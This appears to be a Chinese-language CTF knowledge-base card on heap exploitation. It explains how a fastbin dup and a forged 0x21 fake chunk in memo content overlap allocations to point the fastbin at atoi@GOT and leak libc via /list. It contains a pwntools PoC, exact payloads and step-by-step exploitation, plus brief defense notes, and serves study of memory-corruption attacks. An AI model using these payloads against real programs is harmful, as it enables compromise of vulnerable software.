---
id: ctf-pwn-heap-fastbin-dup-content-fake-chunk-overlap-got-atoi-leak
title: fastbin dup 重叠分配到 GOT 泄 libc：memo 内容写 aaaaaaaa\x21 伪造 0x21 假 size 让下次分配落到已有块，再写 b*8+0x21*8+atoi@GOT 作 fd，第 4 次 malloc 返回 GOT，/list 读出 atoi
type: scenario
domain: ctf
path: ctf/pwn
technique: fastbin-dup-content-forge-fake-size-overlap-got-atoi-leak
tags:
- ctf
- pwn
- heap
- fastbin
- double-free
- fastbin-dup
- got
- arbitrary-alloc
- libc-leak
- one-gadget
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1401
  verified_at: '2026-12-20T01:11:16+08:00'
  notes: 已对照原文核对 0x21 假块、GOT fd 与 EXP；未复现。
url: /docs/ctf/pwn/ctf-pwn-heap-fastbin-dup-content-fake-chunk-overlap-got-atoi-leak/
draft: false
kb_aliases:
- fastbin dup 伪造 0x21 假块重叠
- aaaaaaaa\\x21 构造 fake heap
- 重叠分配泄 atoi GOT
- fastbin dup 打 GOT 泄 libc
- add 内容伪造 chunk 头
- 第 4 次 malloc 返回 GOT 地址
- memo 内容当假块头
---

## 一句话结论

在已拿到 fastbin dup（两个 0x20 块成环）与堆基址的 HTTP memo 堆题里，/add 每次先 `malloc(0x10)` 结构体、再 `malloc(strlen(memo))` 内容，二者都从同一个 0x20 fastbin 取块；此时提交 memo 内容 `'aaaaaaaa\x21'`（9 字节），第 9 个字节 `0x21` 正好落在下一处假块头的 size 位，构造出一个 size=0x21 的假 chunk，使 fastbin 链的第二个节点指向 0x…f0、下一次 memo 内容分配重叠到 0x…100（一个此前已分配的块）——于是攻击者能把「假块头 + fd 指针」直接写进已有堆块：第二次 add 写入 `'b'*8 + '\x21'*8 + p64(atoi@GOT)`（地址用 `.replace('\x00','')` 去掉高字节 0），原文称第 4 次 malloc 即返回 GOT 地址，随后 `/list` 把该条目内容当字符串读出 atoi 的 GOT 值，得到 libc 基址与 one_gadget（`libc_base + 0x45216`）。

## 原理

- **同 bin 双分配**：条目结构体请求 0x10、内容请求 `strlen(memo)`；memo 长度 ≤8 时内容块也是 0x20。因此 /add 一次就消耗 0x20 fastbin 链上两个节点，链指针推进的可预测性很强。
- **memo 内容即假块头**：fastbin 取块时把被取出块的 fd（数据区前 8 字节）当作下一个节点；把 0x21 这种 size 字节写到恰好的偏移，就能在内容区里凭空造出一个「size=0x21」的假 chunk，让 glibc 的 fastbin size 校验通过并把这个假地址当作下一个待分配节点。
- **原文观察到的链变化**：dup 后 `add('aaaaaaaa\x21', 1)`，pwndbg 显示 fastbin 0x20 变为 `0x12990a0 → 0x12990f0`；0x12990f0 处的数据区是 0x1299100（之前已分配的堆块所在），原文据此指出「第二个 fastbin 为 0x12990f0，所以 memo= 的内容就会被分配在 0x1299100 处」——下一次 memo 内容写到那里就是把既有堆数据覆写成攻击者内容（重叠分配）。
- **把 fd 写成 GOT**：第二次 add 内容 `'b'*8 + '\x21'*8 + p64(elf.got['atoi']).replace('\x00','')` 被写进重叠位置：`'b'*8` 与 `'\x21'*8` 继续充当假块头/尺寸（dump 中 0x…100 为 `bbbb…`、0x…108 为 `0x2121212121212121`），末尾 `p64(atoi@GOT)` 写成 fd。原文称此后「第四次 malloc 到程序 got 表的地址处」，即链头被换成 GOT 地址。
- **/list 读出 atoi**：`GET /list` 按条目打印 content 字符串。第 4 次 malloc 之后，`/list` 输出里 `'aaaaaaaa!'` 条目（`0x21` 即 `'!'`，count 0）的下一行内容就是 atoi 的 GOT 值（`recv(6)` 补齐 8 字节），于是 `libc_base = atoi - libc.symbols['atoi']`、`one_gadget = libc_base + 0x45216`。
- **NUL 约束**：memo 经 `sscanf %s` 与 `strlen` 处理，内容不能含 `\x00`；GOT 地址 0x6030a0 的 8 字节里高 5 字节为 0，用 `.replace('\x00','')` 去掉尾部 0 字节后只剩有效字节（0xa0 0x30 0x60），fastbin fd 读的也是这串字节（其高位在内存中仍是 0）。
- **前提**：上一阶段的内容匹配二次 free 已制造 dup 环、且 `/list` 已泄漏堆基址；目标为旧 glibc（fastbin fd 裸指针、无 safe-linking）。

## 触发条件

- 已构造出 fastbin dup（同一 0x20 块在链上出现两次，见关联卡）；
- 程序存在把用户内容写入指定大小堆块并可从新分配块读取内容的接口（add 内容 + list 回显）；
- 0x20 fastbin 链在两次 add 内可被消耗到假块节点（dup 后连续分配能到达 0x…f0）；
- GOT 可读/可写（部分 RELRO 或无 RELRO），且 libc 有 atoi 符号可算基址；
- `/list` 以字符串形式回显条目内容（读到 `\x00` 截止，故取 6 字节补齐）。

## 利用步骤

1. 承接上一阶段的 dup 环与 `heap_base`；`GET /list` 已能读到 fastbin fd 泄漏。
2. `add('aaaaaaaa\x21', 1)`：让 0x20 内容块的 9 字节内容伪造 size=0x21 假 chunk，fastbin 链变为 `…0x12990a0 → 0x12990f0`，下一次内容分配到 0x1299100（已有块）。
3. `add('b'*8 + '\x21'*8 + p64(elf.got['atoi']).replace('\x00',''), 12345)`：在重叠处写假块头并把 fd 设为 atoi@GOT（0x6030a0）。
4. 原文称第 4 次 malloc 返回 GOT 表地址；随后 `GET /list`，跳过 `'aaaaaaaa!'` 与 `<td>0</td>` 后读下一行内容 6 字节 + 补 2 个 `\x00` 得 `atoi_addr`。
5. `libc_base = atoi_addr - libc.symbols['atoi']`，`one_gadget = libc_base + 0x45216`。
6. 再用同一手法的第二轮 dup 去写 GOT（见关联卡：错位 0x40 假块覆写 sscanf@GOT）。

## PoC

```python
from pwn import *
elf = ELF('./pwn')

add('aaaaaaaa\x21', 1)                 # 9 字节：伪造 size=0x21 假块
add(b'b'*8 + b'\x21'*8 + p64(elf.got['atoi']).replace(b'\x00', b''), 12345)
ls()
p.recvuntil(b'aaaaaaaa!</td><td>0</td></tr><tr><td>')
atoi_addr = u64(p.recv(6).ljust(8, b'\x00'))
libc_base = atoi_addr - libc.symbols['atoi']
one_gadget = libc_base + 0x45216
log.success('atoi: %#x  one_gadget: %#x' % (atoi_addr, one_gadget))
```

## 变体与关联

- **前置阶段**：[[ctf-pwn-heap-countdown-thread-uaf-content-match-refree-fastbin-dup]]（倒计时线程 UAF + 内容匹配重置 count → fastbin dup，/list 泄堆基址）。
- **后续阶段**：[[ctf-pwn-heap-content-size-cap-got-misaligned-0x40-fake-chunk-quote-nul-bypass-sscanf-got-onegadget]]（0x50 内容上限下改打 GOT 错位 0x40 假块覆写 sscanf@GOT + urllib.quote 过 NUL）。
- **同类 GOT 假块手法**：[[binary-pwn-heap-fastbin-dup-got-0x40-byte-fake-size-got-backdoor]]（无 leak 场景靠 GOT 表中天然 0x40 字节当假块 size）、[[binary-pwn-heap-fastbin-dup-bss-chunk-arbitrary-alloc]]（fd 指向 BSS 假块）、[[binary-pwn-heap-fastbin-fd-fake-chunk-bss-arbitrary-alloc]]。
- **同族 libc 泄漏链**：[[ctf-pwn-heap-srand-rand-predict-action-double-free-fastbin-note-array-onegadget]]（fastbin dup 劫持 note 指针数组 view 泄 free@got）。
- **边界**：内容不能含 `\x00`，因此能被「截断后当指针」的地址必须高位是 0（GOT 0x6030a0 正好满足，`.replace('\x00','')` 只留有效字节）；/list 以字符串输出、遇 0 截至，所以泄漏值是低位 6 字节。

## 检测与防御

- **修复**：/add 更新已有条目时不要只写 count，应拒绝或重新分配内容；free 后置空指针（杜绝 dup 来源）；对同一 memo 内容做长度+完整字节校验会破坏「截断匹配」。
- **加固**：开启 Full RELRO 使 GOT 只读（打 __malloc_hook/__free_hook 或其他可写函数指针的难度上升）；升级 glibc（tcache/safe-linking 下 fd 需编码）；`malloc(0x10)` 结构体与内容分不同 bin 或使用安全容器可减少同 bin 双分配的可预测性。
- **检测（CTF 外）**：fastbin 链出现回环或指向非堆地址（GOT/BSS）属明显异常；核心转储中 `fastbin` 头指向只读映射/数据段可作判据。
